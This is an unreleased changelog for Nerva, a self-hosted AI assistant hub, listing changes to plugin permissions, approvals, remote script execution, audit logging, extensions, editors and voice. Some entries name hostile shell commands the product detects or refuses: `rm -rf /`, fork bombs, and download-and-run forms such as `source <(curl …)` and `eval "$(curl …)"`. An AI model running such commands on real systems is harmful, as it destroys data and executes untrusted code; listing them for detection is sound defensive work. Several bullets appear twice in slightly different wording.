# Changelog

## [Unreleased]

- One list shows what every plugin may do, whether it came with Nerva, is an extension or a UI plugin: **Build → Extensions**, or `nerva plugins list`. It says which addresses it may ask, where your data goes and which agents use it.
- When an update of Nerva gives a plugin a new address, agent or other permission, that waits for your review (`nerva plugins review`), and the plugin goes on with what it had. A new plugin waits as a whole. A plugin that you switched off stays off.
- A plugin that you switch off is refused the network at once. Before, one that was already loaded could go on asking until the next restart. The same holds for one that your list `loadset.plugins_only` leaves out.
- **Scripts that the model writes run again, after your yes, and also on another machine of yours (H305, H540).** With `llm.execute_code` on, every script of yours was refused with `cell_denied`. Now you get a request with the whole script. In a kept session one yes covers the later scripts of that chat; without one, each script asks. Name an SSH machine in `llm.execute_code_target`, and scripts run in a closed container there and never here: your keys, project folder and variables stay on this computer, and the container ends by itself within two minutes when Nerva or the line is gone. A script in a session that prints hundreds of lines no longer runs out of time.
- **"Forget everything" now also empties what the running hub holds.** Before, the inbox, the rooms, the notes and the run history of a hub that went on running still showed the forgotten text, and the next message wrote it back to the disk, while the answer said that nothing was left. A store that stays busy is named in the answer, and the terminal command `python -m agents.core.data_purge` waits until Nerva is stopped. A pressed emergency stop now survives a forget; before, the next start came up without it.
- **"Forget everything" now also empties what the running hub holds.** Before, the inbox, the rooms, the notes and the run history of a hub that went on running still showed the forgotten text, and the next message wrote it back to the disk, while the answer said that nothing was left. Recent turns, workflow runs, sub-agents and the last reflection showed it too. A store that stays busy, or a sub-agent that still runs, is named in the answer, and the terminal command `python -m agents.core.data_purge` waits until Nerva is stopped. A pressed emergency stop now survives a forget; before, the next start came up without it.
- **The audit log can no longer be rewritten by blanking its hashes.** With `NERVA_AUDIT_KEY` set, such a table still read as tamper-evident. Retention also no longer prunes a log that does not verify: hashing its rows again would have signed an edited one.
- The share of answers given on your computer no longer counts an answer that a cloud model took part in (a committee with a cloud member).
- `.env.example` sets each name once. The switch and the key for signed skills stood there twice, and the second, empty line won.
- **Your own program can look at a slash command or a messenger's message before Nerva does.** A hook on `command.before` may stop a command or answer for it; one on `message.before` may drop a message or replace its text, and the inbox keeps what was written. Neither can let anybody in, and `/stop`, `/pause` and `/approve` never wait for one. A hook or an extension can also be told when somebody reacts to a Telegram message with an emoji (`reaction.changed`).
- A hook, an extension or an outbound webhook can be told when a request begins to wait for you (`approval.waiting`), when a job ran (`job.completed`) and when older messages leave what the model reads (`context.compacted`): numbers and names only, never the content.
- **A program can ask Nerva which tools and skills it gets.** `GET /v1/toolsets` and `GET /v1/skills` answer for whoever asks: with a guest key only what that key's own messages are given, with an owner key everything, and why a tool is held back. The list is read from what is there at that moment, so a server you connect shows at the next request. `GET /v1/capabilities` now names these addresses too, the runs and the OpenAI-compatible ones.
- **A program of yours can hand Nerva a long task and come back later.** `POST /v1/runs` answers at once with a number for the run. With it the program asks how it goes, follows it live and picks up after a lost connection without missing a word, gives it guidance, stops it, and answers its questions and its approvals. The same request sent twice with one key starts one run. See [Long runs for your own programs](docs/RUNS_API.md).
- **In your code editor you see which file and lines Nerva is at, and can say something while it works.** The card of a read or an edit names the place, such as `src/a.py:10-40`. `/steer <words>` (in Emacs also M-RET) passes your words to the answer that runs, and the chat says so when they came too late.
- **Your code editor can put a Nerva chat in "Read only"**, in the editor's own mode picker: Nerva then reads and answers, and refuses changes, commands and messages until you switch back. An editor cannot choose a mode that asks you less. [Nerva in your editor](docs/ACP_EDITORS.md) says what each answer to a request allows.
- **A copy of a chat in plan mode is in plan mode too.** When you continued such a chat in a new one, in the app or in an editor, the new one could make changes again without `/plan off`.
- The guides that testers and partners follow say what Nerva does today. To open Nerva on a phone, press **I have a guest token** on the sign-in screen; while a user token is set, this computer is asked for it too. The answers about an 8 GB graphics card say that nobody has measured one yet. The test lists no longer send you to look for faults that are repaired.
- Reviews that a GitHub webhook starts leave one place free for a sub-agent of yours. Before, three pull requests opened at once kept every place until their reviews ended.
- An MCP server that is set to start with Nerva also comes up when Nerva was started under the emergency stop: it is connected once you lift the stop. One that you disconnect while Nerva is still starting stays disconnected.
- A skill with a table that shows a download command and names `bash` as its language in the next column is no longer refused outright. It waits for your approval, with the line shown.
- Undoing a large pass of the skill curator takes about a third of the time it took.
- **Connect → Integrations → Who does what**, and `nerva backends` in a terminal, show for each kind of work (search memory, web search, pictures, videos, speech both ways, the browser, long conversations) who does it now, who else could, and what is missing. Nobody is asked anything for it.
- When `VECTOR_BACKEND` names a store that Nerva does not have, search memory stays off and the Remember page says which name is wrong. Before, the page only said that it was off. A blank `VECTOR_BACKEND=` in `.env` now means the usual file on this computer.
- **Ask in the kitchen and hear the answer in the kitchen (H534).** A small computer with a microphone and a loudspeaker becomes a room satellite: pair it under **Settings → Voice support → Room satellites**, switch it on, and run `scripts/room_satellite.py` there. No port is open before you do both. See [Room satellites](docs/VOICE.md#room-satellites-h534).
- **A TV, a tablet or an old laptop can play and show what you approve (H535).** Open `/screen` on it and type the code from **Build → Media director → Screens**. The page itself says whether it plays, an urgent announcement may cut in, and **restore** brings the film back where it was cut. Off until you set it up: [Screens in the house](docs/manual/screens.md).
- The result of an approved restore now says whether the device confirmed it, as the result of a present does.
- **Redirect an answer while it is being written.** **Redirect** beside **Steer**, or `/redirect <message>` in the terminal and on Telegram, stops the model at once and the same answer goes on with your words. What its tools did stays and is not done again.
- An answer that you started on one device can be stopped, steered and redirected from another: **stop reply** in **Work → Sessions**, or the message box of the same chat. A guest still reaches only their own.
- **close** at a conversation in Sessions (`nerva sessions close ID`) ends what it still runs (the reply, a background task, sub-agents, programs, a loop) and puts it away. Nothing is deleted.
- **usage** at a conversation in Sessions shows what it used and how full it is. `/usage` counts each request of an answer that used tools, and names the ones that were stopped or failed, which nobody counted. The context page no longer leaves out a tool that only the owner is offered.
- **Background work** beside the message box also lists the programs that this conversation left running, each with **Stop**. In a chat, `/processes here` lists them and `/processes stop here` ends them. An agent can no longer stop a program that another conversation started, and a program that you start again stays with its conversation.
- **See what one conversation can do right now (H227).** `nerva inspect --session <title>`, `/inspect` in `nerva chat -i` and a field in **Settings → Inspector** show the tools, skills, MCP servers and system prompt that its next message would find, how full its context is, and what plan mode would refuse. The list of skills now also has the ones without a command.
- **`nerva chat` lets you answer a request while the reply is being written (H226).** The card shows the whole command and how long it waits, and after your yes the same reply goes on with the result. Before, the reply ended first and the command ran later. For a `sudo` command you can type the password with the yes: it is not shown, serves that one command and is forgotten after two minutes at most. With **Ask for a yes before /new, /reset or /undo** switched on, the terminal asks too. The record of decisions now says whether you answered on a page, in the terminal or in an editor.
- When Nerva stops answering, more pages say so after 30 seconds and offer to ask again, where they went on loading before: every page of Nerva Workspace, the list of profiles, attachments, **Save to Obsidian**, the Workspace publications of a board, and the sign-in screen on another device. What you save or send is not cut off, and a large file may take its time while it arrives.
- When the hub is out of reach while you answer a question or decide an approval in `nerva chat -i`, the chat says so, keeps it, and lets you try again. Before, it said that you had declined, or that the card stayed queued, without knowing. An approval that nobody decided is offered again when you open its conversation in a terminal.
- A terminal command that runs out of time or is stopped ends with the programs it started. Before, they could go on.
- When the key of the encrypted store is only in the hub's `.env`, `nerva import`, `nerva secrets` and the other commands that work without the hub use it. Before, they made a key of their own, and the hub could not open what they had stored.
- `/verify` works in a project whose `package.json` has a script that is not text, or whose files are not UTF-8.
- An imported memory line that an early version may have cut at 500 characters says so when it asks you, and a line of dashes is no longer offered as a fact.
- **An editor or a small status program can follow your approvals over MCP.** It is told when a request waits for you, is answered or is postponed, and when a conversation goes on, without asking all the time. After a lost connection or a restart it goes on where it was, and an answer that it sends twice counts once. A token can now be for this alone, or only for reading: `nerva mcp inbound token NAME --may events` or `--may read`, or the choice beside the name on the MCP page. It needs `JARVIS_MCP_ROUTE_TOOLS=1` ([MCP_GUIDE.md](docs/MCP_GUIDE.md#follow-approvals-and-answer-them-from-an-editor)).
- **Nerva in Neovim and Emacs, tried with the real editors.** [Nerva in your editor](docs/ACP_EDITORS.md) gives the settings for both, and `scripts/acp_editor_qualify.py` tries them again.
- **A chat in your code editor is offered the coding tools only**: files, commands, scripts, the web, memory, skills, the checklist, a question with choices and looking at a picture. The desktop, the browser, voice, messages, scheduled jobs, the board and the MCP servers you connected are not offered there any more. `llm.editor_tools` is the list; add `mcp__github__*`, for example, to have a server of yours back.
- **A chat that you close in your code editor can be opened again at once.** Before, that was refused for up to five minutes. An answer that runs when you close the chat or the editor ends then; it could go on for half an hour. The editor's list of chats shows their names in Nerva and leaves out those nobody wrote in.
- **A request in your code editor says what it asks in the line beside the Accept key**: the command with where it runs, the file or the arguments. Neovim showed only "Tool 'terminal_run' via RPC" there. A change to a passage of a file is drawn as a diff too, not only a whole file.
- **A video made from a storyboard says which plan it came from (T-0.47).** On the Creative page a plan shows one linked record for each stage, and **make a video of these scenes** takes its scenes over. The video keeps the plan. The page names each stage that you changed since, and **check its files** says whether the video and the files of its scenes are still the same.
- After an install you can check that a model of yours answers: `scripts/install_smoke.py --answer-with <model>` starts this copy of Nerva beside the one you use, with an empty data folder, sends one message to that Ollama model, and passes only when it alone wrote the answer (macOS and Linux). The installer's own check uses a pretend model.
- **The talk key is now Ctrl+Shift+M (⌘⇧M on a Mac) and works in the desktop app too.** Before, it was Ctrl+Shift+Space, which the desktop app takes for its floating chat, so Nerva's pages never got it while that app ran. A key that you chose yourself stays. The floating window now says what the key does, also when Nerva is muted.
- Text that you began in another window keeps the agent you wrote it to when you bring the chat back: words for Frigga no longer stand addressed to Jarvis. When your message box already holds words for another agent, Nerva asks who gets it all and sends nothing before you answer.
- A picture or a file that you paste or drop where it cannot be added now says why: whole files are chosen, vault notes are open, or the message already carries a passage.
- The first page of Nerva (`/v1`) names the files that came with a reply, and says why another one was not sent.
- Under a Telegram conversation, the Comms page names more of what it does not list: a picture or a place that Nerva could not read, a `/deny` that was not accepted, a pairing link, and an answer that was stopped midway.
- An extension update that breaks part way leaves a whole version installed, also when the hub stops in the middle: the one from before keeps running, and the card's result names it. `nerva extensions rollback boats`, or **go back to** on Build → Extensions, brings back an earlier version that Nerva kept.
- `docs/examples/extensions/tide_notes` is a whole extension to copy and change, with the way from its folder to an approval card.
- An extension that hangs on the events it watches no longer takes the events of the other extensions. `nerva extensions show` and Build → Extensions say how often one failed.
- When an update of an extension breaks part way, the version from before stays installed and keeps running, and the result of the card says so. When the hub itself stops in the middle, one whole version is there after the restart. `nerva extensions rollback boats`, or **go back to** on Build → Extensions, brings back an earlier version that Nerva kept.
- The publisher of a pack of extensions can sign it, and `nerva extensions pack install --publisher KEY` takes only a pack that he signed and that nobody changed. The approval card and `nerva extensions show` name the key.
- `nerva extensions pack export --installed boats --files` copies installed extensions beside the pack, so that the same set can be installed on another computer without a network.
- Going back to an earlier version of an acquired skill whose files were damaged is refused. Before, Nerva found nothing to restore and removed the version that was running.
- What an extension can count on from Nerva is published as version 1: what Nerva calls, what each event carries, which modules it may use and its limits. `nerva extensions api` prints it. Inside version 1 things are only added, so an extension that works now keeps working.
- **The terminal chat (`nerva chat -i`) has its own line editor, the same on Linux, macOS and Windows.** Tab opens a menu you can walk, Up takes back a message that waits, Ctrl+G opens your editor, Ctrl+V attaches the picture on the clipboard, Ctrl+R finds in the history, Ctrl+X Ctrl+B takes what you say, and `/mouse on` lets you click, select and scroll in the draft. Ctrl+C no longer loses the draft: Ctrl+Y brings it back. `/keys` lists all keys; `NERVA_CHAT_EDITOR=readline` keeps the old input.
- In `nerva chat -i`, `/queue edit N` changes a message that waits behind the running turn where it stands: it keeps its place, its images and its skills. Before, it went to the end, and Ctrl+C lost it. An editor that fails (Ctrl+X Ctrl+E) no longer loses what you had typed.
- **Leave a long program running on another machine (H588).** Ask for a command in the background on a machine you declared for SSH. The request names the machine, the command, how long it may run and how much it may print. After your yes it goes on there when the connection breaks or Nerva is off; when both are back, Build → Background programs, `/processes` and `nerva processes` go on with its output where they stopped. You can stop it there, and it ends by itself at both limits. While the machine does not answer, the page says that nothing is known of the program. **Execution targets → limits…** now takes a longest lifetime for such a machine.
- When the hub answers that a stored key was replaced or revoked, it no longer sends the old one. Before, the answer could come a moment too early.
- A desktop or browser plan that you approved runs to its last step. Before, the loop breaker took a longer plan (from about ten steps) for a runaway, stopped it part way and then refused every new task until you reset it.
- A stored password that waits for a paired browser is handed over only after the browser has answered the steps before it (when an answer is lost: has named its page since), and only when the page it named last is still on the site you approved. A page that did not open or led elsewhere does not get it, nor does one that you used yourself meanwhile without saying where it is now.
- A guest no longer reads what plays on a device when you marked it private. They read only that the device is in use.
- The Creative page says in plain words how many targets and subtitle lines it takes, instead of naming a file of the program.
- On Home in a window at least 1100 pixels wide, and in the floating window, **Stop this reply**, the text field and **Send** stay on screen together while messages wait on the hub or a long reply runs. The list of waiting messages scrolls in its own place. In a very low window Home itself scrolls.
- **Somebody at another hub that you invite can take part in one room of this one.** They write in it, read what is said from the moment they joined, in its order, and see which message an answer belongs to. They see nothing else of this hub, and **revoke** ends it at once.
- **A room that two of your hubs share takes messages on one of them at a time, also when they cannot reach each other.** A hub that comes back after it was replaced waits until it has heard from the other one. A hub that may only be out of reach is taken over after a time of silence that you choose, or at once when you say that it is switched off. See [Two hubs](docs/TWO_HUBS.md).
- **Choose a conversation, a model or a skill with the keyboard alone.** In the app, press Ctrl+K and run **Choose a conversation…**, **Choose a model…** or **Choose a skill…**: type to narrow the list, the arrow keys move, Enter chooses. In `nerva chat -i`, `/switch`, `/model` and the new `/skills` open such a list. A model or a skill becomes the start of your message, and a draft you already have is kept.
- **A slash command completes as you type it, its arguments too.** In the message box, in the Quickbar and with Tab in `nerva chat -i`: `/voi`, then `/voice al`. The list is what you may run right now, with your quick commands, skills and bundles. The arrow keys choose, Tab takes, Esc closes; nothing is sent until you send it.
- **The Quickbar understands the chat's commands.** A mistyped one such as `/sesion` shows the same choices as the chat, and a name that is a page and a command, such as `/memory`, asks which one you mean. The command that you choose goes into the message box, for you to send. The chat's own "Did you mean" now also finds your quick commands, skills and bundles.
- A sub-agent that works in the background finishes its task after the answer that started it. Before, it stopped after its first tool and said that its context was too large.
- A setting that you put back as it was when Nerva started is no longer listed as waiting for a restart.
- `nerva config set` and the Configuration page can change a `.env` file that starts with a byte order mark, as some Windows editors write it.
- The approval card reads the command inside `watch '…'`, `script -c '…'`, `flock <file> …` and `alias x='…'`. One that Nerva never runs, such as `rm -rf /`, is refused there too, and so is a fork bomb of any name.
- Keys of GitLab, Hugging Face, npm and NVIDIA are masked where they stand alone, and so are `AccountKey=…`, `echo … | sudo -S` and `parola wifi: …`.
- The hub answers other pages while it masks a long list, such as many waiting approvals.
- A skill that tells you to run `docker compose run -u user:group …`, or `docker run` with the options on several lines, is no longer kept on this computer as if that were a password.
- An imported chat whose messages share the same second keeps both of two equal messages when it grows long.
- When you accept a proposed job twice at the same moment, the second answer says that its setup is not confirmed yet. Before, it said that the setup did not finish.
- **Nerva points at what you may not have found yet (H663).** A short tip stands beside a part of the page after twenty quiet seconds, at most once every six hours, and never during an answer, over a dialog or beside a draft. Close it and it does not come back in that browser. **Stop showing tips**, or **Settings → Personalisation → Tips**, ends them.
- A tip or tour of an agent waits until its answer is finished and you are not typing. With tips off nothing is shown, and the agent is told so. Tips can be closed with Escape, are read out by a screen reader, and speak Romanian.
- **Reset the look in one step (H617).** **Settings → Personalisation → Reset the look** (or Ctrl+K, `reset the look`) names what changes, asks, and puts the theme, scheme, typeface, density, layout, motion and accent back to what Nerva ships, on every browser. The language and your own themes stay.
- When an administrator has set one choice of look, you can change the others again. Before, every change on Personalisation was refused then, and stayed "not synced". The page says which choices are set.
- The names on the lines of the sample map on the Memory page are readable in the dark themes. Before, they were black.
- **Look into a PDF, a notebook, an OpenDocument file, an EPUB or an RTF under Attach → Files, page by page (H576).** You see the text that an agent would read in the same file, what that text leaves out, and you can go to the pages, sheets, slides or cells you name (`3-7`) and to the end of a long sheet. An agent can ask for the same pages of a file in your folders. For an old Word, Excel or PowerPoint file both say why it is not read and what to save it as.
- **A document reads the same wherever you give it to Nerva (H444).** The file tool, **Whole file** in the app, `@file:` in a message and Telegram now give the same text of the same file. `@file:` and Telegram also take the documents they turned away before: `@file:` PDF and Office files, Telegram notebooks, EPUB, RTF and OpenDocument files. Each says what the text leaves out, with page numbers, and where a long file was cut. Old Word, Excel and PowerPoint files, files with a password and Apple files are refused with what to do; before, an agent got their raw bytes as if they were text. Dates and percentages in an Excel file read as they are shown, comments in a Word file are included, and long notebooks are no longer cut off.
- **Nerva names the pages of a PDF, and the slides of a deck, that are a picture (H536)**: scans that carry only a page number or a stamp, pages from a scanner or a print driver, charts that fill a page, and text that was turned into outlines. Before, one such page in a long report was not mentioned.
- **Say "Hey Jarvis" to the computer Nerva runs on, with nothing more to download.** A wake word model comes with Nerva now; only `pyaudio` for the microphone is still yours to add. **Settings → Voice support → Wake word** says what is ready and what is missing, without the internet, and sets up the model for any other word, such as "Nerva", when you press the button.
- **The wake words you type are the ones that work.** A change counts while Nerva listens, a word can be the name of an agent, and a word nobody can hear is named with the reason instead of being ignored.
- **A bar on every page names an open microphone and has a Stop.** Stop closes the microphone of Nerva's computer and keeps it closed until you start it again. A phone's is named and closes when the phone lets go. Before, the hub wrote the microphone off and went on listening.
- **WAKE WORD on a page is heard by your own hub**, not by the maker of the browser. The recognition of the browser is a choice of its own, **BROWSER**.
- **Your own program or extension can hear more of what Nerva does (H567).** New moments are a model that is asked, answers or fails, a sub-agent and a card of the board that begin or end, and a chat that moves to a new conversation, also in Telegram. `nerva hooks events` lists them all, says at which ones a program may stop something, and where the events of Hermes are. Each program hears events in the order they happened.
- **Your own program or extension can hear more of what Nerva does (H567).** New moments are a model that is asked, answers or fails, a sub-agent and a card of the board that begin or end, and a chat that moves to a new conversation, also in Telegram. `nerva hooks events` lists them all, says at which ones a program may stop something, and where the events of Hermes are. Each program hears the events that it watches in the order they happened.
- **Withdrawing your agreement to an extension also stops what it is being told (H615).** Its container is stopped at once and the events that wait for it are dropped; so it is when you agree to less, and when Nerva stops. Before, a container could go on for up to a minute.
- **A hook that you switch off or remove starts nothing more (H622).** Events that wait for it are dropped at once, also one that waited for its turn to run.
- A hook on a Telegram message is told which conversation the message belongs to. Before, that was empty.
- When Nerva finishes an answer after another page took its microphone and gave it back, the sign for an open microphone keeps saying what the microphone does now.
- A card whose worker Nerva's rules refuse no longer leaves one more record on the board every minute.
- A browser plan can be approved with `/approve` in a chat, also one for a browser that you lent. Before, the hub's own checksums on the request looked like a secret, so the chat sent you to the Decision Inbox.
- A guest who is kept apart from your conversations is no longer offered the browsers you lent, and cannot ask for a plan in one of them.
- **Set the volume, the brightness and the lock of a Windows computer through Nerva.** Ask in chat, or choose the action under Build → Operator: volume, sound off and on, brightness of a built-in screen, play, next and previous, lock, and display off. Each waits for your yes first. They were listed before, but nothing carried them out. Recording the screen is off that list, because Nerva does not do it.
- `nerva import plan` and `nerva import apply` name what they leave behind: the other files of a skill, each skill that is skipped or refused with the reason, and each memory line that is refused with its file and line number. Before, they only counted them, and the other files were not mentioned.
- **What only the first page of Nerva (`/v1`) could do is on the current pages.** **Work → Decisions** denies a request that was asked several times with one press. Connect makes a chat box for a web page, shows the line to copy, and withdraws it. **Usage and cost** has the recent turns with the time of each step, and erases them. Trust says who is stopped and why, and what the guardrails masked or blocked. Memory takes a fact that you add, ranks all items by use, and lists the names in your messages.
- **What only the first page of Nerva (`/v1`) asked the hub for is on the current pages.** **Work → Decisions** denies a request that was asked several times with one press. Connect makes a chat box for a web page, shows the line to copy, and withdraws it. **Usage and cost** has the recent turns with the time of each step, and erases them. Trust says who is stopped and why, and what the guardrails masked or blocked. Memory takes a fact that you add, ranks all items by use, and lists the names in your messages.
- When Nerva replaces a passage in a file, it finds the passage also when the model got spaces, indentation, blank lines or typographic quotes wrong, and writes the new lines at the depth of the file. When the passage stands in more than one place, the model hears at which lines before you are asked. A passage that is only similar, and a patch that was cut off, are refused and the file stays as it is. The card under **Work → Decisions** says when the text was not found word for word.
- When Nerva replaces a passage in a file, it finds the passage also when the model got spaces, indentation, blank lines or typographic quotes wrong, and writes the new lines at the depth of the file. When the passage stands in more than one place, the model hears at which lines before you are asked. A passage that is only similar, and a patch that was cut off, are refused and the file stays as it is; so are new lines that can be meant at two depths. The card under **Work → Decisions** says when the text was not found word for word, and when new lines are given the indentation of the line they follow.
- **Give a chat a lane in a git project from the side of the chat page (H196).** Open **Projects** there: it lists your projects, the lanes in their repositories (each a folder on a branch of its own), what is not committed in them and which chat works there. **New lane…** begins one at the base branch you pick, with a new chat, this one or nobody in it. **Move this chat here** attaches the open chat, also to a lane of another project. You can make, rename and extend projects there; projects with a name need the board (`llm.kanban`).
- **Work → Heartbeats shows what the last round of each agent said, when it was, and whether it was sent to you.** Each heartbeat shows its next run, where all of them read "stopped" before, and one that you stop stays in the list so that you can start it again. Nothing is sent in your quiet hours or under the emergency stop, and a check whose service did not answer, such as a calendar that is not connected, is no longer called done. The hours of a heartbeat are now on your clock (Settings, `general.timezone`), also when the computer keeps another one: on such a hub the rounds move to the hour that their file says.
- You can add a Git repository as a source of extensions and search what it offers, on Build → Extensions or with `nerva extensions source add` and `search`. A card lists what it holds at one commit, and a newer commit is a card again. An installed extension says which source, address and commit it came from.
- A pack of extensions can pin a member to one commit of a Git repository, `pack show` says whether exactly that is installed and active, and `pack activate` asks about each member on its own.
- The card that installs an extension shows all of its lines in the decision inbox: what it asks for, where it is from and its digests. Before, it showed the names of four of them.
- You can install an extension from the address of a public Git repository, on Build → Extensions or with `nerva extensions install --git`. You read its code first, an approval card names the exact commit, and the hub signs what you accepted. The page also shows what each installed extension asked for beside what you granted, looks for an update, and removes one with everything that belongs to it.
- An installed extension can be looked at, updated and removed in a terminal: `nerva extensions show boats` puts what it asked for beside what you granted, `update` sends a newer version to a card, and `remove` takes away the extension with your agreement and every version of it. `consent` and `activate` take its id as well as its file.
- **An agent's heartbeat runs the checks that Nerva has, and you can read what they said.** The checks about the weather, the news, this computer and its security named skills that do not exist. **▶ now** on Work → Heartbeats shows each answer, and a check that Nerva does not have says "not run" instead of "executed". The weather and the news stay off until you turn on `autonomy.heartbeat_weather_news`, and what a round found is sent to you only when you name a place in `autonomy.heartbeat_channels`.
- The board page lists your boards also when one of them is a link to another place, or when the folder of one is gone.
- A card that you reopen goes back to the reviewer it had, unless you choose another one. The card shows who that is.
- The board page follows live changes on a new Nerva from the start, before the first card.
- On the night after the clock goes forward, the daily spending limit starts again and a heartbeat set for just after midnight runs. When the clock goes back, the nightly backup runs once, not twice.
- A job whose messages you have all sent again or closed is no longer reported as a failed delivery.
- A command that downloads something and runs it is named as such in more spellings (`curl … |& sh`, `… | env A=1 bash`, `source <(curl …)`, `eval "$(curl …)"`), and also when the download, `chmod +x` and the run stand on lines of their own.
- Saving a model setting no longer cuts off the reply that your local model is writing.
- `/plan` and other replies of an agent you chose by name no longer end with the agent's `[learn: …]` note.
- After `/verify`, `/processes`, `/project discover` or a `/reload_mcp` that lists tools, the conversation counts as holding text from outside, because a project, a program or a server wrote it.
- A chat that is kept because it changed while you deleted it keeps its recall entries from an earlier embedding model or search store too.
- When a new message stops the background review before the model was asked, the learning screens say so.
- What a message cost before it was cut off no longer counts twice toward the daily cloud limit for work it had started.
- The page of an agent shows what your hub says: its model, channel, heartbeat, model policy and plugins. Before, a live hub's page mixed in the sample model, a made-up number of memory facts and, when the persona could not be read, a sample persona. The samples are shown in Demo only.
- The page of an agent says that its recent runs, or its persona, could not be read and why, and "No runs yet." when there are none.
- The **Voice** button says before you press it that speech recognition is not ready on this computer.
- **Install Nerva with the partner settings in one step (GAP-0).** `./install.sh --partner` (Windows: `INSTALL.bat --partner`) installs as before, then turns on the `design_partner` posture and the hardened mode, makes the key of the audit log without showing it, asks which agents may use the plugins that send something out, and checks the result. A second run changes nothing. Without the option the installer writes no setting.
- On the Files page you can move a file or a folder to another folder, after your yes. When a name is taken, an upload or a move shows the file that has it, and you keep both or replace it. A replaced file goes to the trash of the computer.
- The Files page puts a file or a folder in the trash after your yes, so you can get it back, and opens the file manager with the file selected when you sit at the computer Nerva runs on. **download** asks where to save in the browsers that can (Chrome, Edge), and a copied picture can be pasted on the list.
- The Artifacts page shows one type at a time (images, files, links, notes, tables and numbers, tips), in pages of 24. Pictures you attached show themselves, and **Show text** shows what a PDF says, page by page.
- Web search and page reading can go through your Nous Portal account, each after a question of its own: `nerva portal tools`, or details on the Nous Portal row in Integrations. `nerva portal proxy on` lets your own programs on this computer ask the account's model at `/v1/nous` without getting your sign-in. All of it is off until you turn it on. `nerva portal info` shows how it stands, and `nerva portal open` opens your plan.
- Web search and page reading can go through your Nous Portal account, each after a question of its own: `nerva portal tools`, or details on the Nous Portal row in Integrations. `nerva portal proxy on` lets your own programs on this computer ask the account's model at `/v1/nous` without getting your sign-in. All of it is off until you turn it on. `nerva portal info` shows how it stands, and `nerva portal open` opens your plan. If you already use the account for chat, Nerva asks you once more to read and allow it, because its text now names these uses; until then it does not answer.
- **Install a colour theme made for VS Code (H212).** **Settings → Personalisation → Themes from elsewhere** searches the VS Code Marketplace or opens a `.json` or `.vsix` file, shows the theme on Nerva before you keep it, and installs, uses and removes it. The colours of a signature, of the stop and of the states stay as they are, and a colour that would make something hard to read is changed and named.
- **Let agents discuss a topic among themselves (H656).** Give a room a topic, the agents and a limit of turns and minutes, on the Rooms page or with `nerva rooms discuss`. Nerva gives each agent its turn on a local model and goes on when you close the page, also after a restart. You find all of it in the room, and **stop** ends it at once.
- A guest who is signed in with the user token can rename or delete only the rooms that a guest made. Before, a guest could delete yours.
- **Turn a storyboard into one video (H516).** On the Creative page, scenes made of pictures and clips from your media gallery, or of new clips that a video service makes from your words, become one video on this computer, with transitions and the sound of the clips. You approve each new clip with the most it can cost, and then the video. A restart orders no clip twice.
- Two still pictures of two seconds make a video of four seconds. Before, it lasted a twelfth of a second. A transition or an effect that cannot be made is refused by its name; before, it became a hard cut or was left out.
- **See who says what in a recording, and when (H529).** **Words of a recording**, under **Settings → Voice support**, takes an audio file and shows each part with its time. A speech program or a transcription server of your own that tells people apart adds who speaks, and such a voice note reaches the model on Telegram as a dialogue. Set `voice.stt_engine` to `server` and `voice.stt_server_url` to use a server on this computer or in your home network; services of the internet are refused.
- **A long answer is read aloud to its end on Telegram (H528).** Before, a voice note stopped after 1,500 characters. Now it reads up to 6,000, about seven minutes, as one voice note, or as several numbered ones when it is too long for one. `voice.spoken_reply_max_chars` changes how much. With a cloud voice that longer text goes to the service. When something is left out or does not arrive, the chat says so, and `/cancel` ends the reading.
- **Say how much a command may use, and keep a container between commands (H280).** Under **Build → Execution targets → limits…** each target takes a longest time, memory, processors, programs at once, files and a lifetime, as far as it can be held to them. A command that passes one is ended with all it started, and the answer says which. With **Keep a session**, commands for a container go into one that stays, with a folder of its own; when that container is killed or the hub restarts, the next command goes on in a new one with the same files.
- **Say how much a command may use, and keep a container between commands (H280).** Under **Build → Execution targets → limits…** each target takes a longest time, memory, processors, programs at once, files and a lifetime, as far as it can be held to them. A command that passes one while it runs is ended with all it started, and the answer says which. With **Keep a session**, commands for a container go into one that stays, with a folder of its own; when that container is killed or the hub restarts, the next command goes on in a new one with the same files.
- **Choose where commands run (H219).** **Build → Execution targets** shows this computer, the container and your SSH machines, says what keeps commands from each, and lets you choose one. The model, your quick commands and `/verify` go there when nobody names another. A request that already waits keeps the target written on it, and a target that is off is refused before you are asked.
- A terminal chat that was killed, or whose window was closed, is offered by the next `nerva chat -i`. `/switch` goes on with it: a reply that was being written is read on from its first word, and the chat says how many messages had not been sent.
- Ctrl+C in `nerva chat -i` works at once each time. Now and then it had no effect until the next key.
- On a Mac, Ctrl+C in `nerva chat -i` stops the running reply. With the line editor that Python has there, it only said "draft cleared" once a message had been sent.
- `nerva chat -i` shows each tool while it runs: when it starts, how it ended, that it waits for your approval, and how long a slow one has been out. Before, no such line was ever drawn. What you were typing stays on the screen when a line comes in between.
- A command written under a photo, a video or a voice note on Telegram, such as `/status`, runs at once. Before, the file was downloaded and described first, and the description went into the command.
- When a file named in a reply is not sent on Telegram, the thread on the Comms page says why, as the chat does. Before, it named every file as one to attach, sent or not.
- You can delete a room, or the copy this hub keeps of another hub's room, on the Rooms page and with `nerva rooms delete`. A copy that no longer matches its room has the button beside it.
- **Update all** on the Gateways page asks the Action Kernel about each machine. One that it refuses is not contacted, and the others are asked.
- An MCP server that you disconnect while it is starting, or while it waits for its turn to start, stays disconnected and offers no tools.
- The audit log shows when a program on this computer tries a wrong token at the address where local MCP servers use their keys.

- **Undo a command on another machine (H442).** With `NERVA_TERMINAL_CHECKPOINTS=1`, the files of the folder are kept before an approved SSH command that can delete or replace them, also when the command fails or the line breaks. `/rollback` shows what changed and, after your yes, puts back what nobody changed since and names the rest. If the files cannot be kept first, the command does not run.
- **Undo a command on another machine (H442).** With `NERVA_TERMINAL_CHECKPOINTS=1`, the files of the folder are kept before an approved SSH command that is known to delete or replace files (`rm`, `mv`, `cp`, `sed -i`, `git reset` and others, listed in `docs/FLAGS.md`), also when the command fails or the line breaks. `/rollback` shows what changed and, after your yes, puts back what nobody changed since and names the rest. If the files cannot be kept first, the command does not run.
- **Make a theme of your own, choose how wide the pages are, and see both from the first moment (H134).** **Settings → Personalisation → Make a theme** changes the colours, typefaces and corners of a theme, says which colours would be hard to read, and saves it to a file if you like. **Layout** is standard, wide or centred. The page now arrives in your look: before, a new browser, or one where you had changed the look on another device, showed the standard theme first and then switched.
- **Use a picture, video or search program that Nerva does not know (H517).** Give its address under Connect → Integrations → Your own media backends. Searches and videos go to it after you read what it will receive. The same list shows the speech programs, browsers and machines you registered, and how to add one.
- A video that takes longer than about half a minute is no longer stopped as a runaway loop.
